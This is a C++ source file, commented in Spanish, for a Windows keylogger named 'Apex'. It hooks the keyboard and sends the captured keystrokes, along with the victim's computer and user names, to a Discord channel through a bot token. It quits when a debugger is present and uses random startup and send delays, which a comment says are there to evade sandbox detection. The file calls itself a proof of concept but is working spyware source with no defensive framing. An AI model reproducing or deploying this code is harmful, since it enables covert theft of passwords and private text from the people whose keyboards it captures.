#include "DiscordBotLogger.h"
#include <windows.h>
#include <string>
#include <vector>
#include <cstdio>
#include <cstring>

namespace {

constexpr int kColorSession = 0x2ECC71;   // verde
constexpr int kColorBatch = 0x5865F2;     // blurple
constexpr size_t kMaxTextBytes = 3000;    // deja margen para las ``` y el limite 4096
constexpr size_t kMaxMessagesPerBatch = 8;

std::string GetEnv(const char* name) {
    char buf[1024] = {0};
    const DWORD n = GetEnvironmentVariableA(name, buf, sizeof(buf));
    return (n > 0 && n < sizeof(buf)) ? std::string(buf) : std::string();
}

std::string ExeDirectory() {
    char path[MAX_PATH] = {0};
    if (!GetModuleFileNameA(NULL, path, MAX_PATH)) {
        return std::string();
    }
    std::string full(path);
    const size_t pos = full.find_last_of('\\');
    return (pos == std::string::npos) ? std::string() : full.substr(0, pos + 1);
}

// Lee "clave=valor" de un ini simple; ignora comentarios y espacios.
std::string ReadIniValue(const std::string& path, const char* key) {
    FILE* f = nullptr;
    if (fopen_s(&f, path.c_str(), "r") != 0 || !f) {
        return std::string();
    }
    char line[1024] = {0};
    const size_t keyLen = strlen(key);
    std::string value;

    while (fgets(line, sizeof(line), f)) {
        char* p = line;
        while (*p == ' ' || *p == '\t') {
            ++p;
        }
        if (*p == '#' || *p == ';' || *p == '\0') {
            continue;
        }
        if (_strnicmp(p, key, keyLen) != 0) {
            continue;
        }
        char* eq = strchr(p, '=');
        if (!eq) {
            continue;
        }
        char* v = eq + 1;
        while (*v == ' ' || *v == '\t') {
            ++v;
        }
        char* end = v + strlen(v);
        while (end > v && (end[-1] == '\r' || end[-1] == '\n' || end[-1] == ' ' || end[-1] == '\t')) {
            --end;
        }
        value.assign(v, static_cast<size_t>(end - v));
        break;
    }
    fclose(f);
    return value;
}

// Acepta --token=VALOR, --token "VALOR" y --token VALOR.
std::string ArgValue(const std::string& cmd, const char* name) {
    const std::string flag = std::string("--") + name;
    size_t pos = cmd.find(flag);
    if (pos == std::string::npos) {
        return std::string();
    }
    pos += flag.size();
    while (pos < cmd.size() && (cmd[pos] == ' ' || cmd[pos] == '\t')) {
        ++pos;
    }
    if (pos < cmd.size() && cmd[pos] == '=') {
        ++pos;
    }
    if (pos >= cmd.size()) {
        return std::string();
    }
    if (cmd[pos] == '"') {
        const size_t end = cmd.find('"', pos + 1);
        return (end == std::string::npos) ? std::string() : cmd.substr(pos + 1, end - pos - 1);
    }
    const size_t end = cmd.find_first_of(" \t", pos);
    return cmd.substr(pos, (end == std::string::npos) ? std::string::npos : end - pos);
}

bool LoadCredentials(const std::string& cmdLine, std::string& token, std::string& channel) {
    const std::string iniPath = ExeDirectory() + "apex.ini";

    // Prioridad: linea de comandos > variables de entorno > apex.ini
    token = ReadIniValue(iniPath, "token");
    channel = ReadIniValue(iniPath, "channel");

    const std::string envToken = GetEnv("APEX_TOKEN");
    const std::string envChannel = GetEnv("APEX_CHANNEL");
    if (!envToken.empty()) {
        token = envToken;
    }
    if (!envChannel.empty()) {
        channel = envChannel;
    }

    const std::string argToken = ArgValue(cmdLine, "token");
    const std::string argChannel = ArgValue(cmdLine, "channel");
    if (!argToken.empty()) {
        token = argToken;
    }
    if (!argChannel.empty()) {
        channel = argChannel;
    }

    return !token.empty() && !channel.empty();
}

std::string IsoNow() {
    SYSTEMTIME st = {};
    GetSystemTime(&st);
    char buf[32] = {0};
    sprintf_s(buf, "%04d-%02d-%02dT%02d:%02d:%02dZ",
              st.wYear, st.wMonth, st.wDay, st.wHour, st.wMinute, st.wSecond);
    return std::string(buf);
}

std::string HumanBytes(size_t bytes) {
    char buf[48] = {0};
    if (bytes < 1024) {
        sprintf_s(buf, "%zu B", bytes);
    }
    else if (bytes < 1024 * 1024) {
        sprintf_s(buf, "%.1f KB", bytes / 1024.0);
    }
    else {
        sprintf_s(buf, "%.1f MB", bytes / (1024.0 * 1024.0));
    }
    return std::string(buf);
}

} // namespace

DiscordBotLogger::DiscordBotLogger()
    : running(true), senderThread(NULL), startedAt(0), batchSeq(0) {
    keyLogger.SetCallback([this](const std::string& msg) {
        OnKeyMessage(msg);
    });
}

DiscordBotLogger::~DiscordBotLogger() {
    running = false;
    if (senderThread) {
        WaitForSingleObject(senderThread, 3000);
        CloseHandle(senderThread);
    }
}

bool DiscordBotLogger::Initialize(const char* cmdLine) {
    std::string token;
    std::string channel;
    if (!LoadCredentials(cmdLine ? cmdLine : "", token, channel)) {
        // Sin credenciales no tiene sentido arrancar: antes se enviaba a ciegas
        // con un token de ejemplo y Discord devolvia 401 en cada lote.
        OutputDebugStringA("[APEX] Falta token o canal: usa apex.ini, "
                           "APEX_TOKEN/APEX_CHANNEL o --token/--channel\n");
        return false;
    }

    discordBot.SetToken(token);
    discordBot.SetChannel(channel);

    // Identidad de la sesion para poder correlacionar los lotes en el canal.
    char computer[MAX_COMPUTERNAME_LENGTH + 1] = {0};
    DWORD csize = sizeof(computer);
    GetComputerNameA(computer, &csize);
    hostName = computer;

    char user[256] = {0};
    DWORD usize = sizeof(user);
    GetUserNameA(user, &usize);
    userName = user;

    char sid[32] = {0};
    sprintf_s(sid, "%08lX", (GetTickCount() ^ (GetCurrentProcessId() << 16)) & 0xFFFFFFFFu);
    sessionId = sid;
    startedAt = GetTickCount64();

    if (IsDebuggerPresent()) {
        return false;
    }

    // Jitter de arranque para no coincidir con la firma temporal del sandbox.
    Sleep(5000 + (GetTickCount() % 10000));

    if (!keyLogger.Initialize()) {
        return false;
    }

    // El hilo de envio se crea solo si el hook quedo instalado; antes arrancaba
    // en el constructor, incluso cuando Initialize iba a devolver false.
    senderThread = CreateThread(NULL, 0, SenderThreadProcStatic, this, 0, NULL);
    return senderThread != NULL;
}

void DiscordBotLogger::Run() {
    MSG msg;
    while (GetMessage(&msg, NULL, 0, 0)) {
        TranslateMessage(&msg);
        DispatchMessage(&msg);
    }
}

void DiscordBotLogger::OnKeyMessage(const std::string& message) {
    // El mensaje ya esta en la cola del keylogger; el hilo de envio lo recoge.
    (void)message;
}

std::string DiscordBotLogger::Elapsed() const {
    const ULONGLONG seconds = (GetTickCount64() - startedAt) / 1000;
    char buf[48] = {0};
    if (seconds < 60) {
        sprintf_s(buf, "%llus", seconds);
    }
    else if (seconds < 3600) {
        sprintf_s(buf, "%llum %llus", seconds / 60, seconds % 60);
    }
    else {
        sprintf_s(buf, "%lluh %llum", seconds / 3600, (seconds % 3600) / 60);
    }
    return std::string(buf);
}

bool DiscordBotLogger::SendSessionStart() {
    Embed embed;
    embed.title = "Apex · sesión iniciada";
    embed.description = "Captura de teclado activa. Los lotes siguientes llegan cada 15-45 s.";
    embed.color = kColorSession;
    embed.fields = {
        { "Equipo", hostName, true },
        { "Usuario", userName, true },
        { "PID", std::to_string(GetCurrentProcessId()), true },
        { "Sesión", sessionId, true },
        { "Inicio", IsoNow(), true },
#ifdef _WIN64
        { "Arquitectura", "x64", true },
#else
        { "Arquitectura", "x86", true },
#endif
    };
    embed.footer = "Apex POC · " + hostName;
    embed.timestamp = IsoNow();
    return discordBot.SendEmbed(embed);
}

bool DiscordBotLogger::SendBatch() {
    const std::vector<std::string> messages = keyLogger.PeekMessages(kMaxMessagesPerBatch);
    if (messages.empty()) {
        return false;
    }

    // Se acumulan varios buffers en un solo embed para no gastar un mensaje por
    // cada 1,5 KB (y para no chocar con el rate limit del canal).
    std::string text;
    size_t count = 0;
    for (const auto& message : messages) {
        if (count > 0 && text.size() + message.size() > kMaxTextBytes) {
            break;
        }
        text += message;
        ++count;
    }

    // Si el usuario teclea ``` se cerraria el bloque de codigo del embed.
    for (char& c : text) {
        if (c == '`') {
            c = '\'';
        }
    }

    Embed embed;
    embed.title = "Apex · pulsaciones";
    embed.description = "```\n" + text + "\n```";
    embed.color = kColorBatch;
    embed.fields = {
        { "Equipo", hostName, true },
        { "Usuario", userName, true },
        { "Lote", std::to_string(batchSeq + 1), true },
        { "Capturado", HumanBytes(keyLogger.GetTotalKeys()), true },
        { "Activo", Elapsed(), true },
        { "Sesión", sessionId, true },
    };
    embed.footer = "Apex POC · " + hostName;
    embed.timestamp = IsoNow();

    if (discordBot.SendEmbed(embed)) {
        keyLogger.PopMessages(count);
        ++batchSeq;
        return true;
    }
    // Si falla no se descarta nada: se reintenta en el siguiente ciclo.
    return false;
}

DWORD WINAPI DiscordBotLogger::SenderThreadProcStatic(LPVOID lpParam) {
    DiscordBotLogger* logger = static_cast<DiscordBotLogger*>(lpParam);
    return logger->SenderThread();
}

DWORD DiscordBotLogger::SenderThread() {
    SendSessionStart();

    while (running) {
        Sleep(15000 + (GetTickCount() % 30000));
        if (!running) {
            break;
        }
        SendBatch();
    }
    return 0;
}
